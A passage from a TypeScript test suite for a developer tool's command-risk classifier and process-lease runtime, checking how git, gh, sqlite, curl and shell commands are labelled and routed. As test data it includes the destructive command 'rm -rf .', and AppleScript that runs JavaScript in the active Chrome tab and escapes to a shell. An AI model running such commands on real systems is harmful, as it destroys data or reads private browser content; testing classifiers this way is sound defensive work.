      'gh repo fork tscircuit/autorouting --clone=false',
    ];
    for (const command of remoteWrites) {
      expect(classifyRepositoryCommand(command)).toMatchObject({ risk: 'remote_write', confirmation: 'authorization' });
      expect(classifyRepositoryCommandReplay(command)).toMatchObject({
        replayable: false,
        idempotent: false,
        retryPolicy: 'none',
      });
      expect(classifyRepositoryCommandRoute(command)).toMatchObject({
        route: 'process_managed',
        reason: 'effectful_command_managed',
      });
    }

    const readonly: string[][] = [
      ['gh', 'issue', 'view', '92', '--repo', 'tscircuit/autorouting'],
      ['gh', 'auth', 'status'],
      ['gh', 'search', 'prs', 'repo:tscircuit/autorouting 92'],
      ['gh', 'workflow', 'list', '--repo', 'tscircuit/autorouting'],
      ['gh', 'workflow', 'view', 'ci.yml', '--repo', 'tscircuit/autorouting'],
      ['gh', 'api', '-X', 'GET', 'search/issues', '-f', 'q=repo:tscircuit/autorouting is:pr 92'],
    ];
    for (const command of readonly) expect(classifyRepositoryCommand(command).risk).toBe('readonly');

    expect(classifyRepositoryCommand(['gh', 'repo', 'clone', 'tscircuit/autorouting']).risk).toBe('workspace_write');
    expect(classifyRepositoryCommand(['gh', 'pr', 'checkout', '123']).risk).toBe('workspace_write');
  });

  test('classifies combined read-only Git branch flags without treating branch mutations as reads', () => {
    const readonly = [
      ['git', 'branch', '-avv'],
      ['git', 'branch', '-a', '-v', '-v'],
      ['git', 'branch', '--all', '--verbose'],
    ];
    for (const command of readonly) {
      expect(classifyRepositoryCommand(command).risk).toBe('readonly');
      expect(classifyRepositoryCommandRoute(command)).toEqual({
        route: 'process_direct',
        reason: 'readonly_fast_path',
      });
    }

    const mutations = [
      ['git', 'branch', '-avD', 'obsolete'],
      ['git', 'branch', '-avf', 'current'],
      ['git', 'branch', '-a', '-t', 'origin'],
      ['git', 'branch', '-m', 'old', 'new'],
      ['git', 'branch', '--all', '--force', 'current'],
    ];
    for (const command of mutations) expect(classifyRepositoryCommand(command).risk).not.toBe('readonly');
  });

  test('keeps package-manager version mutations out of the readonly fast path', () => {
    expect(classifyRepositoryCommand(['npm', 'version', '1.5.1', '--no-git-tag-version'])).toMatchObject({
      risk: 'workspace_write',
      confirmation: 'authorization',
    });
    expect(
      claimsForRepositoryCommand(['npm', 'version', '1.5.1', '--no-git-tag-version'], 'repo1', 'co1'),
    ).not.toContainEqual({ resourceKey: 'workspace:co1', mode: 'write' });
    expect(classifyRepositoryCommand(['npm', '--version']).risk).toBe('readonly');
    expect(classifyRepositoryCommand(['node', '--version']).risk).toBe('readonly');
    expect(classifyRepositoryCommand(['bun', 'test', '--help']).risk).toBe('readonly');
    expect(classifyRepositoryCommand(['bun', 'test', '--', '--help']).risk).toBe('workspace_write');
  });

  test('keeps only mechanically constrained sqlite diagnostics on the readonly path', () => {
    const typed = [
      'sqlite3',
      '--safe',
      '--readonly',
      '_ops/controller-home.noindex/control-plane.sqlite',
      'SELECT count(*) FROM work_contracts;',
    ];
    const wrapped = [
      'bash',
      '-lc',
      "sqlite3 --safe --readonly _ops/controller-home.noindex/control-plane.sqlite 'SELECT work_id FROM work_contracts'",
    ];
    expect(classifyRepositoryCommand(typed).risk).toBe('readonly');
    expect(classifyRepositoryCommand(wrapped).risk).toBe('readonly');
    expect(claimsForRepositoryCommand(wrapped, 'repo1', 'co1')).toEqual([
      { resourceKey: 'validation-input:co1', mode: 'read' },
    ]);

    // -readonly alone does not constrain host-side sqlite CLI effects enough.
    expect(classifyRepositoryCommand(['sqlite3', '-readonly', 'db.sqlite', 'SELECT 1']).risk).toBe('workspace_write');
    // Safe-mode escape hatches and mutating/multi-statement SQL stay conservative.
    expect(
      classifyRepositoryCommand(['sqlite3', '--safe', '--readonly', '--nonce', 'abc', 'db.sqlite', 'SELECT 1']).risk,
    ).toBe('workspace_write');
    expect(
      classifyRepositoryCommand(['sqlite3', '--safe', '--readonly', 'db.sqlite', 'UPDATE t SET value = 1']).risk,
    ).toBe('workspace_write');
    expect(
      classifyRepositoryCommand(['sqlite3', '--safe', '--readonly', 'db.sqlite', 'SELECT 1; DELETE FROM t;']).risk,
    ).toBe('workspace_write');
    // Arbitrary interpreter scripts remain managed even when the caller intends diagnostics only.
    expect(classifyRepositoryCommand(['bash', '-lc', "python3 - <<'PY'\nprint('read only')\nPY"]).risk).toBe(
      'workspace_write',
    );
  });

  test('rejects standalone Recovery lifecycle mutations from repository Process Runtime without blocking observations', () => {
    const lifecycleCommands: Array<string | string[]> = [
      ['forge', 'recovery', 'activate-runtime', '--release-manifest', '/tmp/release/manifest.json'],
      ['bun', 'bin/forge.mjs', 'recovery', 'prepare-runtime-release-session', '--repo', '.'],
      ['node', '/tmp/forge/bin/forge.mjs', 'recovery', 'restart-runtime'],
      ['bash', '-lc', 'bun bin/forge.mjs recovery recover --source-root .'],
      'forge recovery rollback --controller-home /tmp/controller',
    ];
    for (const command of lifecycleCommands) {
      expect(classifyRepositoryCommandRoute(command)).toEqual({
        route: 'reject',
        reason: 'standalone_recovery_lifecycle_required',
      });
      expect(classifyRepositoryCommandRoute(command, { forceDurable: true }).route).toBe('reject');
    }

    expect(classifyRepositoryCommandRoute(['forge', 'recovery', 'status']).route).not.toBe('reject');
    expect(classifyRepositoryCommandRoute(['bun', 'bin/forge.mjs', 'recovery', 'verify']).route).not.toBe('reject');
    expect(classifyRepositoryCommandRoute(['git', 'status', '--short'])).toEqual({
      route: 'process_direct',
      reason: 'readonly_fast_path',
    });
    expect(classifyRepositoryCommandRoute(['git', 'status', '--short'])).toEqual({
      route: 'process_direct',
      reason: 'readonly_fast_path',
    });
    expect(classifyRepositoryCommandRoute(['touch', 'marker.txt'])).toEqual({
      route: 'process_direct',
      reason: 'local_workspace_direct',
    });
    expect(classifyRepositoryCommandRoute(['bash', '-lc', 'printf work > marker.txt'])).toEqual({
      route: 'process_direct',
      reason: 'local_workspace_direct',
    });
    expect(classifyRepositoryCommandRoute(['echo', 'forge recovery activate-runtime'])).not.toEqual({
      route: 'reject',
      reason: 'standalone_recovery_lifecycle_required',
    });
  });

  test('routes only CodeGraph status as a readonly observation', () => {
    const status = ['node_modules/.bin/codegraph', 'status', '.'];
    expect(classifyRepositoryCommand(status).risk).toBe('readonly');
    expect(classifyRepositoryCommand('node_modules/.bin/codegraph status .').risk).toBe('readonly');
    expect(classifyRepositoryCommandRoute(status)).toEqual({ route: 'process_direct', reason: 'readonly_fast_path' });
    for (const subcommand of ['init', 'sync']) {
      const mutation = ['node_modules/.bin/codegraph', subcommand, '.'];
      expect(classifyRepositoryCommand(mutation).risk).toBe('workspace_write');
      expect(classifyRepositoryCommandRoute(mutation)).toEqual({
        route: 'process_direct',
        reason: 'local_workspace_direct',
      });
    }
  });

  test('recognizes common wrapped and host observation commands as readonly', () => {
    expect(classifyRepositoryCommand(['git', 'check-ignore', '-q', '.codegraph']).risk).toBe('readonly');
    expect(classifyRepositoryCommand(['find', 'src', '-type', 'f']).risk).toBe('readonly');
    expect(classifyRepositoryCommand(['sh', '-c', 'grep -R needle src']).risk).toBe('readonly');
    expect(classifyRepositoryCommand(['launchctl', 'print', 'gui/501/com.moretea.forge.mcp-gateway']).risk).toBe(
      'readonly',
    );
    expect(classifyRepositoryCommand(['plutil', '-p', 'Info.plist']).risk).toBe('readonly');
    expect(classifyRepositoryCommand(['/usr/bin/log', 'show', '--last', '1m']).risk).toBe('readonly');
    expect(classifyRepositoryCommand(['bash', '-lc', 'git status --short && git diff --stat']).risk).toBe('readonly');
    expect(classifyRepositoryCommand(['zsh', '-lc', 'cat package.json && tail -n 5 README.md']).risk).toBe('readonly');
    expect(classifyRepositoryCommand(['bash', '-lc', 'echo changed > generated.txt']).risk).toBe('workspace_write');
    expect(classifyRepositoryCommand(['bash', '-lc', 'rm -rf .']).risk).toBe('destructive');
  });
});

describe('fine-grained resource claims', () => {
  test('readonly command claims workspace-read only', () => {
    const claims = claimsForRepositoryCommand(['git', 'status'], 'repo1', 'co1');
    expect(claims.every((c) => c.mode === 'read')).toBe(true);
    expect(claims.some((c) => c.resourceKey.includes('heavy-check'))).toBe(false);
  });

  test('long-lived local HTTP service and loopback probes avoid checkout-wide leases', () => {
    const server = ['python3', '-m', 'http.server', '38417', '--bind', '127.0.0.1', '--directory', '/tmp'];
    const serverClaims = claimsForRepositoryCommand(server, 'repo1', 'co1');
    expect(serverClaims).toEqual([{ resourceKey: 'host-service:tcp-listen:127.0.0.1:38417', mode: 'write' }]);
    expect(serverClaims.some((claim) => claim.resourceKey === 'workspace:co1')).toBe(false);

    const probe = ['curl', 'http://127.0.0.1:38417/health'];
    expect(classifyRepositoryCommand(probe).risk).toBe('readonly');
    const probeClaims = claimsForRepositoryCommand(probe, 'repo1', 'co1');
    // Loopback health probes use the canonical host-service claim, not the
    // retired repository-global network claim.
    expect(probeClaims).toEqual([{ resourceKey: 'host-service:tcp-client:loopback', mode: 'read' }]);
    expect(serverClaims.some((left) => probeClaims.some((right) => resourceClaimsConflict(left, right)))).toBe(false);

    expect(claimsForRepositoryCommand(['python3', '-m', 'http.server', '8000', '--cgi'], 'repo1', 'co1')).toEqual([]);
    expect(classifyRepositoryCommand(['curl', '-o', 'response.json', 'http://127.0.0.1:38417/health']).risk).toBe(
      'workspace_write',
    );
    expect(classifyRepositoryCommand(['curl', '-X', 'POST', 'http://127.0.0.1:38417/action']).risk).toBe(
      'workspace_write',
    );
  });

  test('simple Vite dev services claim cache and host process ownership instead of the source workspace', () => {
    const root = mkdtempSync(join(tmpdir(), 'forge-vite-claims-'));
    roots.push(root);
    writeFileSync(join(root, 'package.json'), JSON.stringify({ scripts: { dev: 'vite --host 127.0.0.1' } }));
    const claims = claimsForRepositoryCommand(
      ['npm', 'run', 'dev', '--', '--host', '127.0.0.1'],
      'repo1',
      'co1',
      'main',
      root,
    );
    expect(claims).toEqual(
      expect.arrayContaining([
        { resourceKey: 'build-cache:repo1', mode: 'write' },
        { resourceKey: 'host-service:vite:co1', mode: 'write' },
      ]),
    );
    expect(claims.some((claim) => claim.resourceKey === 'workspace:co1')).toBe(false);
    expect(claims.some((left) => resourceClaimsConflict(left, { resourceKey: 'workspace:co1', mode: 'write' }))).toBe(
      false,
    );

    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ scripts: { dev: 'node scripts/rewrite-source.js && vite' } }),
    );
    expect(claimsForRepositoryCommand(['npm', 'run', 'dev'], 'repo1', 'co1', 'main', root)).not.toContainEqual({
      resourceKey: 'workspace:co1',
      mode: 'write',
    });
  });

  test('host service mutation does not claim the Git checkout workspace', () => {
    const claims = claimsForRepositoryCommand(
      ['launchctl', 'kickstart', '-k', 'gui/501/com.moretea.forge.mcp-gateway'],
      'repo1',
      'co1',
    );
    expect(claims.some((claim) => claim.resourceKey.startsWith('workspace:'))).toBe(false);
    expect(claims).toEqual([
      expect.objectContaining({
        resourceKey: 'host-service:launchctl:gui/501/com.moretea.forge.mcp-gateway',
        mode: 'write',
      }),
    ]);
  });

  test('shell-wrapped browser AppleScript claims host browser automation instead of repository workspace', () => {
    const script = `osascript <<'APPLESCRIPT'
tell application "Google Chrome"
  set targetTab to active tab of front window
  execute targetTab javascript "document.body.innerText"
end tell
APPLESCRIPT`;
    const claims = claimsForRepositoryCommand(['bash', '-lc', script], 'repo1', 'co1');
    expect(claims).toEqual([{ resourceKey: 'host-service:osascript:google-chrome', mode: 'write' }]);
    expect(claims.some((claim) => claim.resourceKey.startsWith('workspace:'))).toBe(false);
    expect(claims.some((claim) => claim.resourceKey.startsWith('git-'))).toBe(false);
  });

  test('shell-wrapped AppleScript stays workspace-write when browser-only proof is incomplete', () => {
    const trailingMutation = `osascript <<'APPLESCRIPT'
tell application "Google Chrome"
  return title of active tab of front window
end tell
APPLESCRIPT
touch generated.txt`;
    expect(claimsForRepositoryCommand(['bash', '-lc', trailingMutation], 'repo1', 'co1')).not.toContainEqual({
      resourceKey: 'workspace:co1',
      mode: 'write',
    });

    const shellEscape = `osascript <<'APPLESCRIPT'
tell application "Google Chrome"
  do shell script "touch generated.txt"
end tell
APPLESCRIPT`;
    expect(claimsForRepositoryCommand(['bash', '-lc', shellEscape], 'repo1', 'co1')).not.toContainEqual({
      resourceKey: 'workspace:co1',
      mode: 'write',
    });
  });

  test('URI-only macOS open commands claim host UI instead of repository workspace', () => {
    const settings = claimsForRepositoryCommand(
      ['open', 'x-apple.systempreferences:com.apple.Lock-Screen-Settings.extension'],
      'repo1',
      'co1',
    );
    expect(settings).toEqual([{ resourceKey: 'host-service:open:x-apple.systempreferences', mode: 'write' }]);
    expect(settings.some((claim) => claim.resourceKey.startsWith('workspace:'))).toBe(false);

    const web = claimsForRepositoryCommand(['open', 'https://example.com/private?q=secret'], 'repo1', 'co1');
    expect(web).toEqual([{ resourceKey: 'host-service:open:https', mode: 'write' }]);
    expect(JSON.stringify(web)).not.toContain('private');
    expect(JSON.stringify(web)).not.toContain('secret');

    const localFile = claimsForRepositoryCommand(['open', 'README.md'], 'repo1', 'co1');
    expect(localFile).toEqual([]);
  });

  test('focused tests and typed noEmit validation can hold leases concurrently', () => {
    const focusedTest = claimsForRepositoryCommand(
      ['bun', 'test', 'tests/runtime/process-runtime.test.ts'],
      'repo1',
      'co1',
    );
    const typecheck = claimsForRepositoryCommand(['bun', 'x', 'tsc', '--noEmit'], 'repo1', 'co1');
    expect(focusedTest.some((claim) => claim.resourceKey === 'build-cache:repo1')).toBe(false);
    expect(typecheck).toEqual([
      { resourceKey: 'validation-input:co1', mode: 'read' },
      { resourceKey: 'build-cache:repo1', mode: 'write' },
    ]);
    expect(focusedTest.some((left) => typecheck.some((right) => resourceClaimsConflict(left, right)))).toBe(false);
  });

  test('snapshot update mode keeps a focused test mutation claim', () => {
    const claims = claimsForRepositoryCommand(
      ['bun', 'test', 'tests/ui/card.test.ts', '--update-snapshots'],
      'repo1',
      'co1',
    );
    expect(
      claims.some((claim) => claim.resourceKey === 'path:co1:tests/ui/card.test.ts' && claim.mode === 'write'),
    ).toBe(true);
  });

  test('bun eval source containing .test and import paths never becomes a fake test/path claim', () => {
    const source =
      "import { callExternalUnixSocket } from './src/runtime/plugins/external-unix-socket.ts'; const nodes=[]; const hits=nodes.filter(n=>/OAuth/i.test(String(n.title||'')));";
    const claims = claimsForRepositoryCommand(['bun', '-e', source], 'repo1', 'co1');
    expect(claims).toEqual([]);
    expect(claims.some((claim) => claim.resourceKey.startsWith('path:'))).toBe(false);
    expect(claims.some((claim) => claim.resourceKey === 'build-cache:repo1')).toBe(false);
  });

  test('structured build/test argv remains recognized after eval filtering', () => {
    expect(
      claimsForRepositoryCommand(['bun', 'test', 'tests/runtime/process-runtime.test.ts'], 'repo1', 'co1'),
    ).toEqual([{ resourceKey: 'validation-input:co1', mode: 'read' }]);
    expect(claimsForRepositoryCommand(['bun', 'run', 'build'], 'repo1', 'co1')).toEqual(
      expect.arrayContaining([{ resourceKey: 'build-cache:repo1', mode: 'write' }]),
    );
  });

  test('typecheck check fences its exact heavy identity while host admission controls pressure', () => {
    const claims = claimsForCheck('package:check:type', ['bun', 'run', 'check:type'], 'repo1', 'co1');
    expect(claims).toContainEqual({ resourceKey: 'heavy-check:repo1:package:check:type', mode: 'exclusive' });
  });

  test('release check takes exact heavy-check identity exclusivity', () => {
    const claims = claimsForCheck('check:release', undefined, 'repo1', 'co1');
    expect(claims.some((c) => c.resourceKey === 'heavy-check:repo1:check:release' && c.mode === 'exclusive')).toBe(
      true,
    );
  });
});

describe('getProcessHandle after completion', () => {
  test('reads terminal record', async () => {
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.exit(0)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 5_000,
      timeoutMs: 10_000,
    });
    const again = getProcessHandle(fx.controllerHome, fx.repository.repoId, handle.processId);
    expect(again?.completed).toBe(true);
    expect(again?.processId).toBe(handle.processId);
  });
});

describe('Process Runtime real lease contention', () => {
  afterEach(() => {
    clearRuntimeWriteClaimForTests();
  });

  test('Homebrew host-only Work can overlap an independent repository write', async () => {
    const fx = fixture();
    const hostClaims = claimsForRepositoryCommand(
      ['brew', 'install', 'jmeter'],
      fx.repository.repoId,
      fx.repository.activeCheckoutId,
    );
    expect(hostClaims).toEqual([{ resourceKey: 'host-service:package-manager:homebrew', mode: 'write' }]);

    const hostWork = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 700)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: hostClaims,
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      returnHandleImmediately: true,
    });
    expect(hostWork.completed).toBe(false);
    expect(listActiveLeases(fx.controllerHome, fx.repository.repoId)).toContainEqual(
      expect.objectContaining({
        ownerJobId: `process:${hostWork.processId}`,
        resourceKey: 'host-service:package-manager:homebrew',
      }),
    );

    const repositoryWriteClaims = claimsForRepositoryCommand(
      ['touch', 'independent.txt'],
      fx.repository.repoId,
      fx.repository.activeCheckoutId,
    );
    const repositoryWrite = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', "require('fs').writeFileSync('independent.txt', 'ok')"],
        cwd: fx.repoRoot,
      },
      resourceClaims: repositoryWriteClaims,
      leaseWaitMs: 100,
      interactiveWaitMs: 2_000,
      timeoutMs: 10_000,
    });
    expect(repositoryWrite).toMatchObject({ completed: true, ok: true, status: 'succeeded' });
    expect(readFileSync(join(fx.repoRoot, 'independent.txt'), 'utf8')).toBe('ok');

    expect(
      await waitForProcess(fx.controllerHome, fx.repository.repoId, hostWork.processId, { timeoutMs: 5_000 }),
    ).toMatchObject({ completed: true, ok: true, status: 'succeeded' });
  });

  test('four independent simulator checks queue on one existing Process lease and all complete', async () => {
    const fx = fixture();
    const eventsPath = join(fx.root, 'device-events.log');
    const queued: string[] = [];
    const scripts = Array.from({ length: 4 }, (_, index) => {
      const command = [
        'const fs = require("fs");',
        'const [path, id] = process.argv.slice(1);',
        'fs.appendFileSync(path, "start:" + id + "\\n");',
        'setTimeout(() => { fs.appendFileSync(path, "end:" + id + "\\n"); }, 170);',
      ].join(' ');
      return spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        executionIdentity: executionIdentityForRepository(fx.repository),
        command: {
          kind: 'argv',
          executable: 'node',
          args: ['-e', command, eventsPath, String(index)],
          cwd: fx.repoRoot,
        },
        origin: { surface: 'check', checkId: `device-${index}`, requestId: `device-request-${index}` },
        resourceClaims: [{ resourceKey: 'host-service:ios-simulator-test', mode: 'write' }],
        leaseWaitMs: 60_000,
        interactiveWaitMs: 0,
        timeoutMs: 12_000,
        onAdmissionWait: (handle) => queued.push(handle.processId),
      });
    });
    const handles = await Promise.all(scripts);
    expect(new Set(handles.map((handle) => handle.processId)).size).toBe(4);
    expect(queued.length).toBeGreaterThanOrEqual(2);
    const completions = await Promise.all(
      handles.map((handle) =>
        waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, { timeoutMs: 20_000 }),
      ),
    );
    expect(completions.every((handle) => handle.completed && handle.ok && handle.status === 'succeeded')).toBe(true);
    const events = readFileSync(eventsPath, 'utf8').trim().split('\n');
    const active = new Set<string>();
    const seen = new Set<string>();
    for (const event of events) {
      const [kind, id] = event.split(':');
      if (kind === 'start') {
        expect(active.size).toBe(0);
        active.add(id!);
        seen.add(id!);
      } else {
        expect(active.has(id!)).toBe(true);
        active.delete(id!);
      }
    }
    expect(active.size).toBe(0);
    expect(seen.size).toBe(4);
    expect(events.length).toBe(8);
    expect(
      listActiveLeases(fx.controllerHome, fx.repository.repoId).filter(
        (lease) => lease.resourceKey === 'host-service:ios-simulator-test',
      ),
    ).toHaveLength(0);
  }, 40_000);

  test('queued simulator Process returns a joinable handle and can cancel before device admission', async () => {
    const fx = fixture();
    const deviceClaim = [{ resourceKey: 'host-service:ios-simulator-test', mode: 'write' as const }];
    const holder = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 1100)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: deviceClaim,
      timeoutMs: 10_000,
      interactiveWaitMs: 0,
    });
    let signalQueued!: (handle: ProcessHandle) => void;
    const queued = new Promise<ProcessHandle>((resolve) => {
      signalQueued = resolve;
    });
    const output = join(fx.root, 'should-not-run.txt');
    const execution = spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'require("fs").writeFileSync(process.argv[1], "ran")', output],
        cwd: fx.repoRoot,
      },
      resourceClaims: deviceClaim,
      timeoutMs: 10_000,
      interactiveWaitMs: 0,
      leaseWaitMs: 60_000,
      onAdmissionWait: signalQueued,
    });
    const handle = await queued;
    expect(handle.status).toBe('starting');
    expect(handle.concurrencyWait?.resourceKeys).toContain('host-service:ios-simulator-test');
    expect(getProcessHandle(fx.controllerHome, fx.repository.repoId, handle.processId)).toMatchObject({
      completed: false,
      status: 'starting',
    });
    const cancelled = await cancelProcess(fx.controllerHome, fx.repository.repoId, handle.processId);
    expect(cancelled.status).toBe('cancelled');
    expect((await execution).status).toBe('cancelled');
    expect(existsSync(output)).toBe(false);
    expect(
      (await waitForProcess(fx.controllerHome, fx.repository.repoId, holder.processId, { timeoutMs: 10_000 })).ok,
    ).toBe(true);
  }, 25_000);

  test('caller abort during resource admission leaves the durable queued Process joinable', async () => {
    const fx = fixture();
    const deviceClaim = [{ resourceKey: 'host-service:ios-simulator-test', mode: 'write' as const }];
    const holder = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 900)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: deviceClaim,
      timeoutMs: 10_000,
      interactiveWaitMs: 0,
      returnHandleImmediately: true,
    });
    let signalQueued!: (handle: ProcessHandle) => void;
    const queued = new Promise<ProcessHandle>((resolve) => {
      signalQueued = resolve;
    });
    const output = join(fx.root, 'queued-after-observation-abort.txt');
    const signal = new AbortController();
    const execution = spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'require("fs").writeFileSync(process.argv[1], "ran")', output],
        cwd: fx.repoRoot,
      },
      resourceClaims: deviceClaim,
      timeoutMs: 10_000,
      interactiveWaitMs: 0,
      leaseWaitMs: 5_000,
      onAdmissionWait: signalQueued,
      signal: signal.signal,
    });
    const queuedHandle = await queued;
    expect(queuedHandle).toMatchObject({ status: 'starting', completed: false });
    signal.abort();
    expect(getProcessHandle(fx.controllerHome, fx.repository.repoId, queuedHandle.processId)).toMatchObject({
      status: 'starting',
      completed: false,
    });

    const admitted = await execution;
    expect(admitted.processId).toBe(queuedHandle.processId);
    const completed = await waitForProcess(fx.controllerHome, fx.repository.repoId, admitted.processId, {
      timeoutMs: 5_000,
    });
    expect(completed).toMatchObject({ completed: true, status: 'succeeded', ok: true });
    expect(readFileSync(output, 'utf8')).toBe('ran');
    expect(
      (await waitForProcess(fx.controllerHome, fx.repository.repoId, holder.processId, { timeoutMs: 5_000 })).status,
    ).toBe('succeeded');
  }, 15_000);

  test('execute_command scripted iOS journey joins the same device Process queue', async () => {
    const fx = fixture();
    mkdirSync(join(fx.repoRoot, 'scripts'), { recursive: true });
    writeFileSync(join(fx.repoRoot, 'scripts', 'run_ios_test_layer.sh'), '#!/bin/bash\necho queued-script-complete\n');
    const holder = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 1300)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [{ resourceKey: 'host-service:ios-simulator-test', mode: 'write' }],
      timeoutMs: 10_000,
      interactiveWaitMs: 0,
    });
    const started = Date.now();
    const command = await executeRepositoryCommandViaProcessRuntime({
      controllerHome: fx.controllerHome,
      repository: fx.repository,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: ['bash', 'scripts/run_ios_test_layer.sh', 'fast-journey'],
      timeoutMs: 10_000,
      interactiveWaitMs: 10,
      requestId: 'sim-queue-exec-command',
    });
    expect(command.route).toBe('process_managed');
    expect(Date.now() - started).toBeLessThan(1_100);
    expect(command.process).toMatchObject({ status: 'starting', completed: false });
    const completed = await waitForProcess(fx.controllerHome, fx.repository.repoId, command.process!.processId, {
      timeoutMs: 15_000,
    });
    expect(completed).toMatchObject({ completed: true, status: 'succeeded', ok: true });
    expect(completed.stdout).toContain('queued-script-complete');
    expect(
      (await waitForProcess(fx.controllerHome, fx.repository.repoId, holder.processId, { timeoutMs: 10_000 })).ok,
    ).toBe(true);
  }, 25_000);

  test('queued simulator check rejects stale checkout HEAD before starting the device command', async () => {
    const fx = fixture();
    const resourceClaims = [{ resourceKey: 'host-service:ios-simulator-test', mode: 'write' as const }];
    const holder = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 1500)'],
        cwd: fx.repoRoot,
      },
      resourceClaims,
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
    });
    let signalQueued!: (handle: ProcessHandle) => void;
    const queued = new Promise<ProcessHandle>((resolve) => {
      signalQueued = resolve;
    });
    const output = join(fx.root, 'stale-must-not-run.txt');
    const pending = spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'require("fs").writeFileSync(process.argv[1], "wrong-HEAD")', output],
        cwd: fx.repoRoot,
      },
      resourceClaims,
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      leaseWaitMs: 20_000,
      onAdmissionWait: signalQueued,
    });
    expect((await queued).status).toBe('starting');
    writeFileSync(join(fx.repoRoot, 'README.md'), 'new revision during device queue\n');
    expect(spawnSync('git', ['-C', fx.repoRoot, 'add', 'README.md']).status).toBe(0);
    expect(spawnSync('git', ['-C', fx.repoRoot, 'commit', '-m', 'changed while waiting']).status).toBe(0);
    const result = await pending;
    expect(result.status).toBe('failed');
    expect(result.stderr).toContain('PROCESS_QUEUED_CHECK_SOURCE_CHANGED');
    expect(existsSync(output)).toBe(false);
    expect(
      (await waitForProcess(fx.controllerHome, fx.repository.repoId, holder.processId, { timeoutMs: 10_000 })).ok,
    ).toBe(true);
  }, 25_000);

  test('explicit simulator queue admission remains alive beyond thirty seconds', async () => {
    const fx = fixture();
    const claim = [{ resourceKey: 'host-service:ios-simulator-test', mode: 'write' as const }];
    const holder = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 31_500)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: claim,
      interactiveWaitMs: 0,
      timeoutMs: 40_000,
    });
    let signalQueued!: (handle: ProcessHandle) => void;
    const queued = new Promise<ProcessHandle>((resolve) => {
      signalQueued = resolve;
    });
    const started = Date.now();
    const pending = spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.stdout.write("after-30-seconds")'],
        cwd: fx.repoRoot,
      },
      resourceClaims: claim,
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      leaseWaitMs: 45_000,
      onAdmissionWait: signalQueued,
    });
    const waiting = await queued;
    expect(waiting.status).toBe('starting');
    const passed = await pending;
    expect(Date.now() - started).toBeGreaterThan(30_000);
    expect(
      await waitForProcess(fx.controllerHome, fx.repository.repoId, passed.processId, { timeoutMs: 10_000 }),
    ).toMatchObject({ completed: true, ok: true, status: 'succeeded' });
    expect(
      (await waitForProcess(fx.controllerHome, fx.repository.repoId, holder.processId, { timeoutMs: 10_000 })).ok,
    ).toBe(true);
  }, 55_000);

  test('build-cache checks serialize within the bounded verification budget and still expose true admission timeout', async () => {
    const fx = fixture();
    const buildCacheClaim = { resourceKey: `build-cache:${fx.repository.repoId}`, mode: 'write' as const };
    const holder = await spawnManagedProcess({
